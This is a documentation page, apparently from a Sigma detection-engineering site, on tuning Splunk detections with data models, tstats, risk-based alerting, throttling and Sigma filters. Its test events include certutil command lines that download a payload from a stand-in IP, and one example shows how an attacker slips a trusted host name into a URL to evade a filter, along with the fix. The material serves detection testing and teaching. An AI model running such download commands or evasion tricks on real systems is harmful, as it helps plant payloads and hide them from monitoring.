---
icon: splunk
title: Hunting and tuning
description: Search data models, score risk, and tune Splunk detections without editing rules.
badges: ["tstats", "RBA", "filters", "savedsearches"]
---

Most Splunk teams reach the same point a few months after they start converting Sigma rules. The searches work, but they are slow, the alert queue is full of repeats, and every exclusion lives in a different place. Some exclusions sit in the search, some in a lookup that an analyst edited last year, and some in a throttle setting nobody remembers adding.

This page covers the four tools that fix that, in the order most teams adopt them. Data models and `tstats` make the searches fast. Risk-based alerting changes what an alert is. Throttling stops repeats. Lookups and Sigma filters hold the exclusions, each for a different kind of fact. The page ends with how the backend writes `savedsearches.conf`, and with Splunk's own content as a reference.

## Data models and tstats

A plain Splunk search reads raw events from the index and extracts fields at search time. That is flexible, but a rule with `Image|endswith` becomes a leading wildcard, and Splunk has to read every event in the window to evaluate it. On a busy endpoint index this turns a 15-minute schedule into a search that runs for minutes.

The [Common Information Model](https://docs.splunk.com/Documentation/CIM/latest/User/Overview) (CIM) solves this in two steps. Add-ons map each vendor's fields onto shared names, so [Sysmon](/docs/sources)'s `Image` and the path field of an EDR (endpoint detection and response) both become `Processes.process_path` in the `Endpoint` data model. [Data model acceleration](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels) then builds summaries of those fields in the background. The `tstats` command searches the summaries instead of the raw events, which is usually much faster.

The [Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk) supports this with two parts that work together. The `splunk_cim` [pipeline](/docs/pipelines) renames Sigma fields to data model fields. The `data_model` output format wraps the result in a `tstats` search. The live editor on this site shows the default format, so the next snippet is the output of `sigma convert -t splunk -p splunk_cim -f data_model` for a certutil rule, with line breaks added for reading.

```spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| `drop_dm_object_name(Processes)`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
```

The `by` clause lists every field the pipeline knows for process creation, so each distinct command line becomes one row. `summariesonly=false` tells `tstats` to read raw events for any time range that acceleration has not summarised yet. That is slower but complete. Pass `-O summariesonly=true` when speed matters more and your scheduled window ends a few minutes in the past.

> [!FIELD] Splunk Threat Research, 2024
> Splunk's own content routes this choice through a [`summariesonly_config` macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml), added in June 2024, whose shipped value is `false`. The vendor that wrote `tstats` chose completeness by default. A detection that misses the newest ten minutes of data is the kind of gap nobody notices until an incident review.

## What the data model cannot hold

The data model is a fixed schema. The `Endpoint.Processes` dataset has no field for a file's description, its company name or its hashes as Sysmon writes them. The `splunk_cim` pipeline refuses any Sigma field it cannot map, so the conversion fails instead of producing a search that never matches.

The rule below hunts for certutil after it has been renamed. It checks both the PE header's original file name and its description. Switch the target menu between `splunk` and `splunk@splunk_cim` and compare the results.

```sigma live targets="splunk,splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
```

The plain `splunk` target converts both branches. The `splunk_cim` target stops with an error that lists the fields it supports for process creation, and `Description` is not among them. Delete the `Description` line and the CIM conversion succeeds, because `OriginalFileName` maps to `Processes.original_file_name`.

That error is the useful outcome. Decide per rule whether it belongs on raw events or on the data model. Rules that depend on Sysmon-only fields stay as raw searches against the Sysmon index. Rules that use common process fields move to `tstats`, where they also cover every EDR that feeds the data model.

> [!WARNING] Regular expressions run after tstats
> A `|re` modifier cannot go inside a `tstats` `where` clause. The backend moves it to a `| regex` command after `tstats`, so the summaries return every row that matches the other conditions first. A rule whose only strong condition is a regular expression gets no speed from the data model.

## Hunting in Splunk

SigmaHQ keeps broad rules in [`rules-threat-hunting/`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting) for this purpose. They are not alerts. Convert them, run them over 30 days, and read the results as a list of leads rather than a queue. The data model makes those long windows affordable.

Splunk's strength in a hunt is stacking. A converted Sigma rule tells you which events match, but a hunt needs to know which matches are rare. Add the aggregation yourself after the converted search. The query below is hand-written and counts how many hosts ran each parent and child pair over the hunt window.

```spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
```

Pairs seen on one or two hosts are where a hunter starts reading. A pair that runs on 4,000 hosts every day is either a management tool or an outbreak, and you will know which within a minute. When a hunt finds something real, write the narrow version back into Sigma as a rule, so the finding becomes a detection on every backend you run.

## Risk-based alerting

The traditional SOC (security operations centre) model raises an alert every time a rule matches. That works when rules are precise, but behaviour rules such as "certutil downloaded a file" or "net.exe listed domain admins" match benign activity every day. Teams either tune them until they miss real attacks or leave them noisy until analysts ignore them.

[Risk-based alerting](https://github.com/splunk/rba) (RBA) in Enterprise Security breaks that trade-off. Each rule writes a risk event, scored and tied to a risk object such as a host or user, into a risk index. Nobody is paged for a single risk event. A separate risk incident rule fires when one object collects enough risk, or enough different rules, in a time window. Five weak signals on one laptop in an hour become one alert with the whole story attached.

That is why many teams moved to RBA. It lets you keep rules that are too noisy to alert on and still use their signal. It also changes how you tune. You stop asking "is this rule precise enough to page someone?" and start asking "is this behaviour worth points?" Enterprise Security 8 renamed the pieces: risk events are now [intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings) and notables are findings.

Sigma has no field for a risk score, so the mapping is yours to define. A workable start is to use the bands that Splunk's [contentctl](https://github.com/splunk/contentctl) uses to derive severity from a score, read in reverse.

| Sigma `level` | Risk score | Treatment |
|---|---|---|
| `informational` | 0 to 20 | Risk only, often not worth writing |
| `low` | 21 to 40 | Risk only |
| `medium` | 41 to 60 | Risk only, the bulk of behaviour rules |
| `high` | 61 to 80 | Risk, and a finding if it fires alone |
| `critical` | 81 to 100 | Finding immediately |

The backend's `savedsearches` format writes the search, and the risk action is a second layer you add. The stanza below is hand-written in the shape that contentctl generates for ESCU detections, with a risk object for the host and user and a threat object for the command line.

```ini [savedsearches.conf (hand-written)]
[Certutil download]
action.risk = 1
action.risk.param._risk_message = certutil downloaded a file on $dest$ as $user$
action.risk.param._risk = [{"risk_object_field": "dest", "risk_object_type": "system", "risk_score": 50}, {"risk_object_field": "user", "risk_object_type": "user", "risk_score": 50}, {"threat_object_field": "process", "threat_object_type": "process"}]
```

> [!FIELD] Splunk Threat Research, 2023
> ESCU's risk incident rule [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires when four or more distinct rules hit one host. Its notes say a count of four or five was "decent in a lab" and may need raising in production. Even the authors treat the threshold as a starting point, so measure yours against a month of your own risk index.

One noisy rule can still push an object over the threshold on its own by firing a hundred times. The [RBA community repository](https://github.com/splunk/rba) collects searches that cap how much score one source can contribute. Use one of them, or count distinct rules rather than summing scores, before you trust the incident rule.

## Throttling and suppression

Throttling answers a different question from tuning. The activity is real and worth one alert, but not one alert every 15 minutes for the rest of the day. A scheduled search that sees the same host running the same backup job raises the same alert on every run until someone mutes it.

Set throttling per entity, never for the whole search. These keys are the same ones contentctl writes for ESCU detections.

```ini [savedsearches.conf (hand-written)]
alert.suppress = true
alert.suppress.fields = dest,user
alert.suppress.period = 4h
```

With RBA in place, throttle the risk incident rule rather than every risk rule. Risk rules that repeat inflate an object's score, which the incident rule should cap or deduplicate itself. Throttling a risk rule hides the repetition from the search that is meant to judge it.

## Lookups or Sigma filters

Every exclusion needs a home, and Splunk offers two. A lookup is a CSV or KV store table that a search consults at run time. A [Sigma filter](/docs/pipelines/filters) is a YAML file that the converter merges into the query. Both work, and teams argue about them because they suit different kinds of facts.

Use lookups for facts about your environment that change often and that someone else owns. The list of vulnerability scanners, the jump hosts, and the VIP users all qualify. The asset team updates them without touching detection code, and every rule that consults the lookup gets the change at once. ESCU builds this in: every detection ends in a filter macro whose shipped definition is `search *`, and you put your lookup there.

Use Sigma filters for exceptions that belong to one rule. "The software deployment agent runs certutil against our package server" is a fact about that rule's [false positives](/docs/first-rule#prove-it-with-events). Keep it next to the rule in Git, review it in the same pull request, and convert it to every backend you run. A lookup edited in the Splunk UI has no review and no history. It is also the easiest place for an exclusion to widen silently.

The rule below catches certutil downloads. The team added a filter for the deployment agent, which fetches packages from `pkg.contoso.com`. Look at the filter tab and the events.

```sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\Windows\\ccmcache\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\a.msi SHA256"}
]
```
```yaml filter focus="9-10"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    CommandLine|contains: 'pkg.contoso.com'
  condition: not selection
```

The deployment agent is quiet, but the second attack is quiet too. The attacker put `pkg.contoso.com` in the path of their own URL, and the filter accepted it. Anything an attacker controls, such as a URL, a file name or a command-line argument, can be made to contain the string you exclude.

Before reading on, try to fix the filter so that the deployment agent stays quiet and both attacks fire. Look for a field in the agent's event that the attacker's command line cannot change, and anchor the URL so it must start with the package server.

## The fixed filter

The fix ties the exclusion to two facts at once. The parent process must be the deployment agent, which an attacker in a `cmd.exe` session cannot fake without much more work. The URL must start with the package server's scheme and host, so the host name cannot appear later in someone else's URL.

```sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\Windows\\ccmcache\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\a.msi SHA256"}
]
```
```yaml filter focus="9-11"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    ParentImage|endswith: '\CCM\CcmExec.exe'
    CommandLine|contains: ' https://pkg.contoso.com/'
  condition: not selection
```

All four events now behave as expected. The leading space in `' https://pkg.contoso.com/'` matters. It requires the URL to begin as its own argument, so `http://203.0.113.7/pkg.contoso.com/` no longer satisfies it. Switch to `splunk@splunk_cim` and the same filter becomes `Processes.parent_process_path` and `Processes.process` terms inside the data model search.

## Shipping savedsearches.conf

The backend's `savedsearches` format writes one stanza per rule, named after the rule's title, with its description and search. If two rules share a title, it appends a counter so Splunk does not merge their stanzas. The output of `sigma convert -t splunk -f savedsearches` for the certutil rule, without a pipeline, looks like this.

```ini [sigma-cli output, savedsearches format]
[default]
dispatch.earliest_time = -30d
dispatch.latest_time = now

[Certutil download]
description = Certutil fetching a file from a URL.
search = Image="*\\certutil.exe" CommandLine="*urlcache*"
```

The `[default]` window of 30 days suits a one-off backfill, not a schedule. Set it on the command line with `-O min_time=-20m -O max_time=-5m`, which also leaves a five-minute delay for late events (see [Late events](/docs/splunk#late-events)). The command line cannot set a cron schedule, a risk action or throttling. The Python backend accepts `query_settings` and `output_settings` for those. Most teams instead merge the generated stanzas with a small per-rule YAML file of Splunk settings in CI.

> [!TIP] Put the index in the pipeline
> The stanza's search has no `index=` term, so it runs against your role's default indexes. Add the index in a pipeline once rather than editing every stanza by hand.

## Splunk's own content as a reference

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU, is the best reference for how Splunk detections should look. It uses its own YAML with SPL, not Sigma, but the two worlds overlap. The ESCU rule [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml) lists SigmaHQ maintainer Nasreddine Bencherchali among its authors.

Four habits are worth copying from it. Every detection has a `type`: `TTP` rules create findings, `Anomaly` rules only add risk, `Hunting` rules are for manual use, and `Correlation` rules read the risk index. Every search ends in its own `_filter` macro. Every detection lists `drilldown_searches` for the analyst. Every detection has a `tests` section that replays recorded attack data from [splunk/attack_data](https://github.com/splunk/attack_data).

When you convert a Sigma rule for Splunk, look up the ESCU equivalent for the same technique. Compare its `where` clause with yours, and borrow its risk objects and drilldowns. The ESCU certutil rule also matches `-verifyctl` and requires `-f` with `-urlcache`, which is a reasonable tuning choice to test against your own data.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk CIM overview](https://docs.splunk.com/Documentation/CIM/latest/User/Overview)
- [Splunk: Accelerate data models](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels)
- [Splunk RBA community repository](https://github.com/splunk/rba)
- [Splunk ES 8: Findings and intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings)
- [Splunk contentctl](https://github.com/splunk/contentctl)
- [contentctl savedsearches template](https://github.com/splunk/contentctl/blob/main/contentctl/output/templates/savedsearches_detections.j2)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [ESCU: Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [Sigma filters](/docs/pipelines/filters)
